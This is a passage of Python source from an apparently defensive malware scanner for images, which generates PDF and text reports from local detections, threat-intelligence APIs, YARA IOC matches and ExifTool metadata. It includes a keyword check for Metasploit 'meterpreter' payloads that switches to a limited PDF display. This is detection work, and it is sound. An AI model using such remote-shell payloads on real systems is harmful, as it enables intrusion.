                file_hash = ha_result.get('hash', '')
                if file_hash and len(file_hash) == 64:  # Valid SHA256
                    ha_link = f"https://www.hybrid-analysis.com/search?query={file_hash}"
                else:
                    ha_link = "https://www.hybrid-analysis.com/"
            ha_click_text = f'<link href="{ha_link}">Click to View Report</link>'
            
            ha_data = [
                [Paragraph('File Hash', body_style), Paragraph(clean_text_for_pdf(ha_result.get('hash', 'N/A')), body_style)],
                [Paragraph('Status', body_style), Paragraph('Analysis Complete', body_style)],
                [Paragraph('Verdict', body_style), Paragraph(clean_text_for_pdf(verdict), body_style)],
                [Paragraph('Threat Score', body_style), Paragraph(str(ha_result.get('threat_score', 'N/A')), body_style)],
                [Paragraph('Risk Level', body_style), Paragraph(clean_text_for_pdf(risk_level), body_style)],
                [Paragraph('HA Link', body_style), Paragraph(ha_click_text, body_style)]
            ]
        elif 'error' in ha_result:
            # Display Error Information
            ha_data = [
                [Paragraph('File Hash', body_style), Paragraph(clean_text_for_pdf(ha_result.get('hash', 'N/A')), body_style)],
                [Paragraph('Status', body_style), Paragraph('<font color="red">API Error / Timeout</font>', body_style)],
                [Paragraph('Error Detail', body_style), Paragraph(clean_text_for_pdf(ha_result['error']), body_style)],
                [Paragraph('Note', body_style), Paragraph('The file might be being analyzed or the API is busy.', body_style)]
            ]
        else:
            # Handle pending, not analyzed, or other statuses
            status_display = ha_result.get('status', 'Unknown')
            if risk_level == 'ANALYSIS_PENDING':
                status_display = 'Analysis Pending'
            elif risk_level == 'NOT_ANALYZED':
                status_display = 'Not in Database'
                
            ha_link = ha_result.get('search_link') or f"https://www.hybrid-analysis.com/search?query={ha_result.get('hash', '')}"
            ha_click_text = f'<link href="{ha_link}">Search Database</link>'
            
            ha_data = [
                [Paragraph('File Hash', body_style), Paragraph(clean_text_for_pdf(ha_result.get('hash', 'N/A')), body_style)],
                [Paragraph('Status', body_style), Paragraph(clean_text_for_pdf(status_display), body_style)],
                [Paragraph('Risk Level', body_style), Paragraph(clean_text_for_pdf(risk_level), body_style)],
                [Paragraph('Note', body_style), Paragraph(clean_text_for_pdf(ha_result.get('note', 'N/A')), body_style)],
                [Paragraph('HA Link', body_style), Paragraph(ha_click_text, body_style)]
            ]
        
        ha_table = Table(ha_data, colWidths=[1.5*inch, 4.5*inch])
        ha_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (0, -1), colors.lightcyan),
            ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
            ('GRID', (0, 0), (-1, -1), 1, colors.black),
            ('VALIGN', (0, 0), (-1, -1), 'TOP'),
        ]))
        story.append(ha_table)
    elif ha_result and ha_result.get('status') == 'skipped':
        # Handle skipped status (e.g., unsupported file type)
        skip_reason = ha_result.get('skip_reason', 'unknown')
        note = ha_result.get('note', 'Analysis skipped')
        
        ha_data = [
            [Paragraph('Status', body_style), Paragraph('<font color="orange">Skipped</font>', body_style)],
            [Paragraph('Reason', body_style), Paragraph(clean_text_for_pdf(skip_reason.replace('_', ' ').title()), body_style)],
            [Paragraph('Note', body_style), Paragraph(clean_text_for_pdf(note), body_style)]
        ]
        
        ha_table = Table(ha_data, colWidths=[1.5*inch, 4.5*inch])
        ha_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (0, -1), colors.lightcyan),
            ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
            ('GRID', (0, 0), (-1, -1), 1, colors.black),
            ('VALIGN', (0, 0), (-1, -1), 'TOP'),
        ]))
        story.append(ha_table)
    else:
        status_text = "Hybrid Analysis skipped or disabled."
        if ha_result and 'skip_reason' in ha_result:
            status_text = f"Status: {ha_result.get('status', 'Disabled')}"
        story.append(Paragraph(status_text, body_style))

    # --- Metadefender Cloud Section ---
    story.append(Spacer(1, 20))
    story.append(Paragraph("Metadefender Cloud Results", subheading_style))

    meta_status = "Not Performed"
    meta_link = "N/A"
    meta_verdict = "N/A"
    meta_ratio = "N/A"
    
    if metadefender_result:
        if metadefender_result.get('status') == 'success':
            meta_status = "Analysis Complete"
            verdict_text = metadefender_result.get('scan_all_result_a', 'Unknown')
            meta_verdict = clean_text_for_pdf(verdict_text)
            
            detected = metadefender_result.get('total_detected_avs', 0)
            total = metadefender_result.get('total_avs', 1)
            meta_ratio = f"{detected}/{total} ({(detected/total*100):.1f}%)"
            
            link_url = metadefender_result.get('link', '#')
            meta_link = f'<link href="{link_url}">Click to View Report</link>'
        else:
            meta_status = clean_text_for_pdf(metadefender_result.get('status', 'Error'))
            meta_verdict = clean_text_for_pdf(metadefender_result.get('error', 'Unknown Error'))

    meta_data = [
        [Paragraph('Status', body_style), Paragraph(meta_status, body_style)],
        [Paragraph('Verdict', body_style), Paragraph(meta_verdict, body_style)],
        [Paragraph('Detection Ratio', body_style), Paragraph(meta_ratio, body_style)],
        [Paragraph('Report Link', body_style), Paragraph(meta_link, body_style)]
    ]
    
    meta_table = Table(meta_data, colWidths=[1.5*inch, 4.5*inch])
    meta_table.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (0, -1), colors.lightgreen),
        ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
        ('GRID', (0, 0), (-1, -1), 1, colors.black),
        ('VALIGN', (0, 0), (-1, -1), 'TOP')
    ]))
    
    story.append(meta_table)
    story.append(Spacer(1, 20))

    # --- AI Analysis Section ---
    if ai_analysis:
        story.append(PageBreak())
        story.append(Paragraph("AI Security Analysis", heading_style))
        ai_text = re.sub(r'[\*#]', '', ai_analysis)
        for para in ai_text.split('\n\n'):
            if para.strip():
                story.append(Paragraph(clean_text_for_pdf(para.strip()), body_style))
                story.append(Spacer(1, 6))

    # --- EXIF Metadata Section ---
    story.append(PageBreak())
    story.append(Paragraph("Forensic Metadata Analysis (via ExifTool)", heading_style))
    if exiftool_data and 'Error' not in exiftool_data:
        # Remove SourceFile if present to avoid redundancy
        metadata_copy = exiftool_data.copy()
        metadata_copy.pop('SourceFile', None)
        
        # Create table data for EXIF metadata
        exif_data_list = []
        for key, value in metadata_copy.items():
            display_key = key.split(':')[-1]  # Remove namespace prefix
            exif_data_list.append([Paragraph(clean_text_for_pdf(display_key), body_style), 
                                  Paragraph(clean_text_for_pdf(str(value)), body_style)])
        
        if exif_data_list:
            exif_table = Table(exif_data_list, colWidths=[1.5*inch, 4.5*inch])
            exif_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
                ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
                ('GRID', (0, 0), (-1, -1), 1, colors.black),
                ('VALIGN', (0, 0), (-1, -1), 'TOP'),
                ('FONTSIZE', (0, 0), (-1, -1), 9)
            ]))
            story.append(exif_table)
        else:
            story.append(Paragraph("No metadata entries found.", body_style))
    else:
        error_msg = exiftool_data.get('Error', 'No metadata was extracted or an error occurred.') if exiftool_data else 'No metadata was extracted.'
        story.append(Paragraph(clean_text_for_pdf(error_msg), body_style))
    
    story.append(Spacer(1, 20))

    # --- Remediation Guidance Section ---
    if remediation_guidance and scan_results:
        story.append(PageBreak())
        story.append(Paragraph("Comprehensive Malware Remediation Guidance", heading_style))
        
        # Split remediation guidance into paragraphs for better PDF formatting
        guidance_lines = remediation_guidance.split('\n')
        current_paragraph = []
        
        for line in guidance_lines:
            if line.strip() == "" or line.startswith("=") or line.startswith("-"):
                if current_paragraph:
                    paragraph_text = '\n'.join(current_paragraph)
                    if paragraph_text.strip():
                        story.append(Paragraph(clean_text_for_pdf(paragraph_text), body_style))
                    current_paragraph = []
                if line.startswith("="):
                    story.append(Spacer(1, 12))
                elif line.startswith("-") or line.startswith("*"):
                    story.append(Spacer(1, 6))
            elif line.startswith("STEP") or line.startswith("[ALERT]") or line.startswith("[PROTECTION]") or line.startswith("[WARNING]") or line.startswith("[CONTACT]"):
                if current_paragraph:
                    paragraph_text = '\n'.join(current_paragraph)
                    if paragraph_text.strip():
                        story.append(Paragraph(clean_text_for_pdf(paragraph_text), body_style))
                    current_paragraph = []
                story.append(Spacer(1, 6))
                story.append(Paragraph(clean_text_for_pdf(line), subheading_style))
            else:
                current_paragraph.append(line)
        
        # Add any remaining paragraph
        if current_paragraph:
            paragraph_text = '\n'.join(current_paragraph)
            if paragraph_text.strip():
                story.append(Paragraph(clean_text_for_pdf(paragraph_text), body_style))
    
    # --- Executive Summary ---
    story.append(PageBreak())
    story.append(Paragraph("Executive Summary", heading_style))
    vt_status = vt_result.get('status', 'Not checked') if vt_result else 'Not checked'
    ha_status = ha_result.get('status', 'Not checked') if ha_result else 'Not checked'
    otx_status = otx_result.get('threat_detected', False) if otx_result and 'error' not in otx_result else 'Not checked'

    summary_data = [
        ['Overall Risk Level', 'HIGH - THREATS DETECTED' if scan_results else 'LOW - CLEAN'],
        ['Local Threats', str(len(scan_results) if scan_results else 0)],
        ['VirusTotal Status', clean_text_for_pdf(vt_status)],
        ['Hybrid Analysis Status', clean_text_for_pdf(ha_status)],
        ['AlienVault OTX Status', 'THREAT DETECTED' if otx_status == True else ('CLEAN' if otx_status == False else 'Not checked')],
        ['AI Analysis', 'Completed' if ai_analysis else 'Not available or not run'],
        ['Recommendation', 'IMMEDIATE ACTION REQUIRED' if scan_results else 'File appears clean, but review API results.']
    ]

    summary_table = Table(summary_data, colWidths=[2*inch, 4*inch])
    summary_table.setStyle(TableStyle([
        ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
        ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
        ('GRID', (0, 0), (-1, -1), 1, colors.black),
        ('VALIGN', (0,0), (-1,-1), 'TOP'),
        ('TEXTCOLOR', (1, 0), (1, 0), colors.red if scan_results else colors.darkgreen)
    ]))
    story.append(summary_table)
    
    # --- String Analysis Section ---
    if string_analysis:
        story.append(PageBreak())
        story.append(Paragraph("String Analysis Results", heading_style))
        story.append(Spacer(1, 12))
        
        # Split string analysis into paragraphs for better PDF formatting
        string_lines = string_analysis.split('\n')
        current_paragraph = []
        
        for line in string_lines:
            if line.strip() == "" or line.startswith("=") or line.startswith("-"):
                if current_paragraph:
                    paragraph_text = '\n'.join(current_paragraph)
                    if paragraph_text.strip():
                        story.append(Paragraph(clean_text_for_pdf(paragraph_text), body_style))
                    current_paragraph = []
                if line.startswith("=") or line.startswith("-"):
                    story.append(Spacer(1, 6))
            else:
                current_paragraph.append(line)
        
        # Add any remaining paragraph
        if current_paragraph:
            paragraph_text = '\n'.join(current_paragraph)
            if paragraph_text.strip():
                story.append(Paragraph(clean_text_for_pdf(paragraph_text), body_style))

    # --- Special handling for Metasploit payloads ---
    # Check if we have Metasploit payloads that might cause PDF generation issues
    has_metasploit = False
    metasploit_count = 0
    
    if scan_results:
        for script_type, info, code in scan_results:
            if "Metasploit" in script_type or (isinstance(code, str) and "meterpreter" in code.lower()):
                has_metasploit = True
                metasploit_count += 1
                print(f"Detected Metasploit payload ({metasploit_count}) - applying special PDF handling...")
                
        # Force special handling for any file with Metasploit content
        if has_metasploit:
            print(f"Enhanced PDF safety mode activated for {metasploit_count} Metasploit payloads")
    
    # --- Build PDF ---
    try:
        # If we have Metasploit payloads, use a more robust PDF generation approach
        if has_metasploit:
            # Create a temporary story with just the essential information
            safe_story = []
            safe_story.append(Paragraph("Advanced Malware Scan Report", title_style))
            safe_story.append(Spacer(1, 20))
            
            # Add file information
            safe_story.append(Paragraph("File Information", heading_style))
            file_info = [
                ['File Name', clean_text_for_pdf(os.path.basename(image_path))],
                ['File Path', clean_text_for_pdf(image_path)],
                ['File Size', f"{os.path.getsize(image_path):,} bytes"],
                ['Scan Date', datetime.now().strftime("%Y-%m-%d %H:%M:%S")],
                ['Local Threats Found', str(len(scan_results)) if scan_results else "0"],
                ['Status', 'THREAT DETECTED' if scan_results else 'CLEAN']
            ]
            info_table = Table(file_info, colWidths=[1.5*inch, 4.5*inch])
            info_table.setStyle(TableStyle([('BACKGROUND', (0, 0), (0, -1), colors.lightgrey), ('FONTNAME', (0, 0), (-1, -1), 'Helvetica-Bold'), ('GRID', (0, 0), (-1, -1), 1, colors.black), ('VALIGN', (0,0), (-1,-1), 'TOP')]))
            safe_story.append(info_table)
            safe_story.append(Spacer(1, 20))
            
            # Add threat information with limited payload content
            if scan_results:
                safe_story.append(Paragraph("Local Threats Detected", heading_style))
                for i, (script_type, info, code) in enumerate(scan_results, 1):
                    safe_story.append(Paragraph(f"Threat #{i}: {clean_text_for_pdf(script_type)}", subheading_style))
                    threat_details = [
                        ['Script Type', clean_text_for_pdf(script_type)],
                        ['Severity', clean_text_for_pdf(info.get('severity', 'N/A').upper())],
                        ['Category', clean_text_for_pdf(info.get('category', 'N/A'))]
                    ]
                    threat_table = Table(threat_details, colWidths=[1.5*inch, 4.5*inch])
                    threat_table.setStyle(TableStyle([('BACKGROUND', (0, 0), (0, -1), colors.mistyrose), ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'), ('GRID', (0, 0), (-1, -1), 1, colors.black)]))
                    safe_story.append(threat_table)
                    safe_story.append(Spacer(1, 10))
                    
                    # For Metasploit payloads, use an extremely limited display
                    if "Metasploit" in script_type or (isinstance(code, str) and "meterpreter" in code.lower()):
                        safe_story.append(Paragraph("Metasploit Payload Detected (Limited Display for PDF Safety):", body_style))
                        
                        try:
                            # Use an ultra-safe approach for Metasploit payloads
                            safe_code = "[Metasploit Payload - Limited content shown for PDF safety]\n\n"
                            
                            # Only show a very small, sanitized snippet
                            if isinstance(code, str):
                                # Aggressively sanitize the snippet
                                snippet = code[:100]  # Reduced from 200 to 100 for extra safety
                                snippet = re.sub(r'[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', '', snippet)
                                snippet = ''.join(c if ord(c) < 128 else '?' for c in snippet)
                                safe_code += snippet + "..."
                            else:
                                # For non-string objects, just show a placeholder
                                safe_code += "[Binary content omitted for safety]"
                                
                            # Use a simpler formatting approach
                            safe_story.append(Preformatted(safe_code, code_style))
                        except Exception as snippet_error:
                            # If even this fails, use an ultra-minimal approach
                            print(f"Error creating Metasploit snippet: {snippet_error}")
                            safe_story.append(Paragraph("[Metasploit payload content omitted for PDF safety]", body_style))
                    else:
                        # For non-Metasploit payloads, use normal formatting
                        safe_story.append(Paragraph("Malicious Code:", body_style))
                        formatted_code = format_malicious_code_for_pdf(code, script_type)
                        safe_story.append(Preformatted(formatted_code, code_style))
                    
                    safe_story.append(Spacer(1, 15))
            
            # Add executive summary
            safe_story.append(PageBreak())
            safe_story.append(Paragraph("Executive Summary", heading_style))
            vt_status = vt_result.get('status', 'Not checked') if vt_result else 'Not checked'
            ha_status = ha_result.get('status', 'Not checked') if ha_result else 'Not checked'
            otx_status = otx_result.get('threat_detected', False) if otx_result and 'error' not in otx_result else 'Not checked'
            
            summary_data = [
                ['Overall Risk Level', 'HIGH - THREATS DETECTED' if scan_results else 'LOW - CLEAN'],
                ['Local Threats', str(len(scan_results) if scan_results else 0)],
                ['VirusTotal Status', clean_text_for_pdf(vt_status)],
                ['Hybrid Analysis Status', clean_text_for_pdf(ha_status)],
                ['AlienVault OTX Status', 'THREAT DETECTED' if otx_status == True else ('CLEAN' if otx_status == False else 'Not checked')],
                ['AI Analysis', 'Completed' if ai_analysis else 'Not available or not run'],
                ['Recommendation', 'IMMEDIATE ACTION REQUIRED' if scan_results else 'File appears clean, but review API results.']
            ]
            
            summary_table = Table(summary_data, colWidths=[2*inch, 4*inch])
            summary_table.setStyle(TableStyle([
                ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
                ('FONTNAME', (0, 0), (0, -1), 'Helvetica-Bold'),
                ('GRID', (0, 0), (-1, -1), 1, colors.black),
                ('VALIGN', (0,0), (-1,-1), 'TOP'),
                ('TEXTCOLOR', (1, 0), (1, 0), colors.red if scan_results else colors.darkgreen)
            ]))
            safe_story.append(summary_table)
            
            # Build the PDF with the safe story
            doc.build(safe_story)
            print("Successfully generated PDF with special handling for Metasploit payload")
        else:
            # Normal PDF generation for non-Metasploit payloads
            doc.build(story)
        return True
    except PermissionError as e:
        print(f"PDF GENERATION ERROR: Permission denied - {e}")
        print("POSSIBLE CAUSES:")
        print("1. The PDF file is currently open in another application (close it and try again)")
        print("2. Insufficient write permissions to the Reports folder")
        print("3. File is being used by another process")
        print("\nSOLUTIONS:")
        print("- Close any PDF viewers that might have the file open")
        print("- Try a different filename")
        print("- Run the scanner as administrator")
        return False
    except Exception as e:
        import traceback
        print(f"PDF GENERATION ERROR: {e}")
        print("Full traceback:")
        traceback.print_exc()
        
        # Attempt recovery with a minimal PDF if the error is related to content
        try:
            print("Attempting recovery with ultra-minimal PDF content...")
            
            # Create a completely new document to avoid any potential issues with the previous one
            recovery_pdf_path = output_pdf_path
            try:
                # If the original path might be causing issues, try a different filename
                if "permission" in str(e).lower() or "access" in str(e).lower():
                    recovery_dir = os.path.dirname(output_pdf_path)
                    recovery_filename = f"emergency_recovery_{os.path.basename(output_pdf_path)}"
                    recovery_pdf_path = os.path.join(recovery_dir, recovery_filename)
                    print(f"Trying alternative filename for recovery: {recovery_pdf_path}")
            except:
                # If any error occurs while trying to create an alternative path, use the original
                recovery_pdf_path = output_pdf_path
            
            # Create a new document with minimal content
            recovery_doc = SimpleDocTemplate(recovery_pdf_path, pagesize=A4)
            minimal_story = []
            
            # Use only the most basic elements to minimize chance of errors
            minimal_story.append(Paragraph("Advanced Malware Scan Report", title_style))
            minimal_story.append(Spacer(1, 20))
            
            # Add basic file information - using only simple strings, no complex objects
            minimal_story.append(Paragraph("File Information", heading_style))
            
            # Create a very simple table with minimal information
            try:
                file_info = [
                    ['File Name', clean_text_for_pdf(os.path.basename(image_path))],
                    ['File Size', f"{os.path.getsize(image_path):,} bytes"],
                    ['Scan Date', datetime.now().strftime("%Y-%m-%d %H:%M:%S")],
                    ['Status', 'THREAT DETECTED - See TXT report for details']
                ]
                info_table = Table(file_info, colWidths=[1.5*inch, 4.5*inch])
                info_table.setStyle(TableStyle([
                    ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
                    ('GRID', (0, 0), (-1, -1), 1, colors.black)
                ]))
                minimal_story.append(info_table)
            except:
                # If even the table creation fails, fall back to simple paragraphs
                minimal_story.append(Paragraph(f"File: {os.path.basename(image_path)}", body_style))
                minimal_story.append(Paragraph(f"Status: THREAT DETECTED", body_style))
            
            minimal_story.append(Spacer(1, 20))
            
            # Add error information
            minimal_story.append(Paragraph("Emergency Recovery Report", heading_style))
            minimal_story.append(Paragraph("An error occurred while generating the full PDF report. Please refer to the TXT report for complete details.", body_style))
            
            # Try to build the minimal PDF
            try:
                recovery_doc.build(minimal_story)
                print(f"Successfully generated emergency recovery PDF at {recovery_pdf_path}")
                return True
            except Exception as build_error:
                print(f"Emergency recovery build failed: {build_error}")
                
                # Last resort - try to create an absolutely minimal PDF with no styling
                try:
                    from reportlab.pdfgen import canvas
                    c = canvas.Canvas(recovery_pdf_path)
                    c.drawString(100, 750, "Advanced Malware Scan Report")
                    c.drawString(100, 730, f"File: {os.path.basename(image_path)}")
                    c.drawString(100, 710, "Status: THREAT DETECTED")
                    c.drawString(100, 690, "Error occurred during PDF generation")
                    c.drawString(100, 670, "Please refer to TXT report for details")
                    c.save()
                    print("Successfully created last-resort minimal PDF")
                    return True
                except Exception as last_error:
                    print(f"Last resort PDF creation failed: {last_error}")
                    return False
        except Exception as recovery_error:
            print(f"Recovery attempt failed: {recovery_error}")
            return False


def create_txt_report(image_path, scan_results, ai_analysis=None, vt_result=None, ha_result=None, otx_result=None, metadefender_result=None, exiftool_data=None, string_analysis=None, ioc_result=None, remediation_guidance=None, output_txt_path="scan_report.txt", file_hash_sha256=None, file_hash_md5=None):
    """Create comprehensive TXT report for easy reading and sharing"""
    try:
        with open(output_txt_path, 'w', encoding='utf-8') as f:
            # Header
            f.write("="*80 + "\n")
            f.write("ADVANCED MALWARE SCAN REPORT - TEXT FORMAT\n")
            f.write("="*80 + "\n\n")
            
            # File Information
            f.write("FILE INFORMATION:\n")
            f.write("-" * 40 + "\n")
            f.write(f"File Name: {os.path.basename(image_path)}\n")
            f.write(f"File Path: {image_path}\n")
            f.write(f"File Size: {os.path.getsize(image_path):,} bytes\n")
            f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Local Threats Found: {len(scan_results) if scan_results else 0}\n")
            f.write(f"Status: {'INFECTED' if scan_results else 'CLEAN'}\n")
            f.write(f"Detection Method: pyexiv2 Library + Multi-layer Scanning + API Analysis\n\n")
            
            # Local Threats Section
            if scan_results:
                f.write("LOCAL THREATS DETECTED:\n")
                f.write("="*50 + "\n\n")
                
                # Apply PHP threat consolidation for consistent reporting
                consolidated_results = consolidate_php_threats_for_pdf(scan_results)
                
                # Apply crypto miner threat consolidation for unified reporting
                consolidated_results = consolidate_crypto_miner_threats(consolidated_results)
                
                # Group threats by encoding pattern and script type
                encoding_groups = {}
                script_type_groups = {}
                
                # First pass: group threats by encoding pattern and script type
                for i, (script_type, info, code) in enumerate(consolidated_results, 1):
                    # Group by script type
                    if script_type not in script_type_groups:
                        script_type_groups[script_type] = []
                    script_type_groups[script_type].append((i, script_type, info, code))
                    
                    # Determine encoding type if present
                    if 'decoded_payload' in info:
                        encoding_type = info.get('encoding', 'Unknown Encoding')
                        if encoding_type not in encoding_groups:
                            encoding_groups[encoding_type] = []
                        encoding_groups[encoding_type].append((i, script_type, info, code))
                
                # Display encoding pattern groups first
                if encoding_groups:
                    f.write("THREATS BY ENCODING PATTERN:\n")
                    f.write("-" * 30 + "\n\n")
                    
                    for encoding_type, threats in encoding_groups.items():
                        f.write(f"Encoding Type: {encoding_type}\n")
                        f.write(f"Number of threats: {len(threats)}\n")
                        f.write(f"Threat IDs: {', '.join([str(t[0]) for t in threats])}\n\n")
                    
                    f.write("="*50 + "\n\n")
                
                # Display script type groups
                f.write("THREATS BY SCRIPT TYPE:\n")
                f.write("-" * 30 + "\n\n")
                
                for script_type, threats in script_type_groups.items():
                    f.write(f"Script Type: {script_type}\n")
                    f.write(f"Number of threats: {len(threats)}\n")
                    f.write(f"Threat IDs: {', '.join([str(t[0]) for t in threats])}\n\n")
                
                f.write("="*50 + "\n\n")
                
                # Display individual threats with unique payloads
                unique_payloads = {}
                for i, (script_type, info, code) in enumerate(consolidated_results, 1):
                    # Create a key based on the payload content
                    if 'decoded_payload' in info:
                        payload_key = str(info['decoded_payload']).strip()
                    else:
                        payload_key = str(code).strip()
                    
                    if payload_key not in unique_payloads:
                        unique_payloads[payload_key] = []
                    unique_payloads[payload_key].append((i, script_type, info, code))
                
                # Now display each unique payload only once
                f.write("UNIQUE THREATS (DEDUPLICATED):\n")
                f.write("-" * 30 + "\n\n")
                
                for payload_key, threats in unique_payloads.items():
                    # Get the first occurrence for display
                    i, script_type, info, code = threats[0]
                    
                    # If multiple threats share the same payload, combine their IDs
                    if len(threats) > 1:
                        threat_ids = [str(t[0]) for t in threats]
                        f.write(f"THREAT #{i} (DUPLICATE IDs: {', '.join(threat_ids)}): {script_type}\n")
                    else:
                        f.write(f"THREAT #{i}: {script_type}\n")
                    
                    f.write("-" * 30 + "\n")
                    f.write(f"Severity: {info.get('severity', 'Unknown').upper()}\n")
                    f.write(f"Category: {info.get('category', 'Unknown')}\n")
                    f.write(f"MITRE ATT&CK: {', '.join(info.get('techniques', [])) or 'N/A'}\n")
                    f.write(f"Description: {info.get('notes', 'No additional info')}\n")
                    
                    # Add string validation information if available
                    if 'confidence' in info:
                        f.write(f"Confidence Level: {info['confidence']}\n")
                    if 'string_validation_score' in info:
                        f.write(f"String Validation Score: {info['string_validation_score']}\n")
                    if 'string_validation_notes' in info and info['string_validation_notes']:
                        f.write(f"String Analysis Findings:\n")
                        for note in info['string_validation_notes']:
                            f.write(f"  - {note}\n")
                    f.write("\n")
                    
                    # Complete Malicious Payload
                    f.write("COMPLETE MALICIOUS PAYLOAD:\n")
                    f.write("-" * 40 + "\n")
                    
                    # Check if this is an encoded payload (XOR, ROT13, etc.)
                    if 'decoded_payload' in info:
                        # For encoded payloads, show both original and decoded
                        # Use original_encoded from info if available, otherwise use code
                        if 'original_encoded' in info:
                            original_code = str(info['original_encoded']).strip()
                        else:
                            original_code = str(code).strip()
                        original_code = re.sub(r'^b[\'"]|[\'"]$', '', original_code)
                        
                        decoded_code = str(info['decoded_payload']).strip()
                        decoded_code = re.sub(r'^b[\'"]|[\'"]$', '', decoded_code)
                        
                        f.write("ORIGINAL ENCODED CONTENT:\n")
                        f.write(f"{original_code}\n\n")
                        f.write("DECODED CONTENT:\n")
                        f.write(f"{decoded_code}\n\n")
                        f.write(f"Original Length: {len(original_code)} characters\n")
                        f.write(f"Decoded Length: {len(decoded_code)} characters\n")
                    else:
                        # Use the matched code snippet
                        clean_code = str(code).strip()
                        clean_code = re.sub(r'^b[\'"]|[\'"]$', '', clean_code)
                        
                        f.write(f"{clean_code}\n\n")
                        f.write(f"Payload Length: {len(clean_code)} characters\n")
                    f.write("="*50 + "\n\n")
            else:
                f.write("LOCAL THREATS: None detected\n\n")
            
            # --- IOC DETECTION SECTION ---
            f.write("IOC DETECTION RESULTS (YARA):\n")
            f.write("="*50 + "\n")
            
            # Hashes
            current_sha256 = file_hash_sha256 if file_hash_sha256 else "N/A"
            current_md5 = file_hash_md5 if file_hash_md5 else "N/A"
            
            # Try to get hashes from vt_result first, as it's a common source
            if current_sha256 == "N/A" and vt_result:
                current_sha256 = vt_result.get('hash', 'N/A') # VT uses 'hash' for SHA256
                current_md5 = vt_result.get('md5', 'N/A')
            
            f.write(f"SHA256: {current_sha256}\n\n")

            if ioc_result:
                f.write("[WARNING] THREATS DETECTED:\n")
                f.write("-" * 30 + "\n")
                for detection in ioc_result:
                    f.write(f"Rule Name: {detection.get('rule_name', 'Unknown')}\n")
                    f.write("-" * 30 + "\n")
                    f.write(f"Description: {detection.get('description', 'N/A')}\n")
                    f.write(f"Severity: {detection.get('severity', 'N/A')}\n")
                    f.write(f"Author: {detection.get('author', 'N/A')}\n")
                    mitre_str = detection.get('mitre_attack', 'N/A')
                    if mitre_str != 'N/A' and not mitre_str.startswith('http'):
                        # Expand IDs to include URLs
                        ids = [id.strip() for id in re.split(r'[, ]+', mitre_str) if id.strip()]
                        expanded_links = []
                        for m_id in ids:
                            if re.match(r'^T\d+(\.\d+)?$', m_id):
                                clean_id = m_id
                                if '.' in clean_id:
                                    file_id = clean_id.replace('.', '/')
                                    url = f"https://attack.mitre.org/techniques/{file_id}/"
                                else:
                                    url = f"https://attack.mitre.org/techniques/{clean_id}/"
                                expanded_links.append(f"{m_id} ({url})")
                            else:
                                expanded_links.append(m_id)
                        mitre_str = ", ".join(expanded_links)
                    
                    f.write(f"MITRE ATT&CK: {mitre_str}\n")
                    
                    matched_strings = detection.get('matched_strings', [])
                    if matched_strings:
                        f.write("Matched Strings:\n")
                        for s in matched_strings:
                            f.write(f"  - {s}\n")
                    
                    encoding_context = detection.get('encoding_context')
                    if encoding_context:
                        f.write(f"\n[ENCODING CONTEXT] Extracted from {detection.get('field', 'Unknown Field')}\n")
                        f.write(f"Encoding Type: {encoding_context.get('encoding_type')}\n")
                        f.write(f"Original Input: {encoding_context.get('original_encoded')}\n")
                        f.write(f"Decoded Payload: {encoding_context.get('decoded_content')[:500]}{'...' if len(encoding_context.get('decoded_content', '')) > 500 else ''}\n")
                    f.write("\n")
                f.write("="*50 + "\n\n")
            else:
                f.write("[OK] No IOCs Detected\n")
                f.write("No malicious patterns matching current YARA rules found.\n")
                f.write("="*50 + "\n\n")

                
            # --- FORENSIC METADATA (via ExifTool) ---
            f.write("FORENSIC METADATA ANALYSIS (via ExifTool):\n")
            f.write("="*50 + "\n")
            if exiftool_data and 'Error' not in exiftool_data:
                data_copy = exiftool_data.copy()
                data_copy.pop('SourceFile', None) # Remove redundant source file

                for key, value in data_copy.items():
                    display_key = key.split(':')[-1]
                    f.write(f"{display_key:<30}: {value}\n")
                f.write("\n")
            else:
                f.write("No forensic metadata was extracted or an error occurred.\n\n")
            
            # VirusTotal Results
            f.write("VIRUSTOTAL ANALYSIS RESULTS:\n")
            f.write("="*50 + "\n")
            if vt_result:
                if 'error' in vt_result:
                    f.write(f"Error: {vt_result['error']}\n")
                elif vt_result.get('status') == 'success':
                    f.write(f"File Hash: {vt_result['hash']}\n")
                    f.write(f"Scan Date: {vt_result['scan_date']}\n")
                    f.write(f"VirusTotal Link: https://www.virustotal.com/gui/file/{vt_result['hash']}?nocache=1\n\n")

                    malicious = vt_result['malicious_detections']
                    suspicious = vt_result['suspicious_detections']
                    total = vt_result['total_engines']
                    clean = total - malicious - suspicious
                    
                    f.write("DETECTION BREAKDOWN:\n")
                    f.write(f"  Malicious Engines:  {malicious:2d}/{total} ({malicious/total*100:.1f}%)\n")
                    f.write(f"  Suspicious Engines: {suspicious:2d}/{total} ({suspicious/total*100:.1f}%)\n")
                    f.write(f"  Clean Engines:      {clean:2d}/{total} ({clean/total*100:.1f}%)\n\n")
                    
                    if malicious > 10:
                        f.write("RISK ASSESSMENT: CRITICAL - Multiple engines detected malware\n")
                    elif malicious > 3:
                        f.write("RISK ASSESSMENT: HIGH - Several engines detected malware\n")
                    elif malicious > 0:
                        f.write("RISK ASSESSMENT: MEDIUM - Few engines detected malware\n")
                    else:
                        f.write("RISK ASSESSMENT: CLEAN - No threats detected\n")
                else:
                    f.write(f"Status: {vt_result.get('status', 'Unknown')}\n")
            else:
                f.write("VirusTotal analysis was not performed.\n")
            f.write("\n")
            
            # HYBRID ANALYSIS RESULTS - UPDATED FOR NEW API STRUCTURE
            f.write("HYBRID ANALYSIS RESULTS:\n")
            f.write("="*50 + "\n")
            if ha_result and 'skip_reason' not in ha_result:
                # Handle successful analysis
                if ha_result.get('status') == 'success':
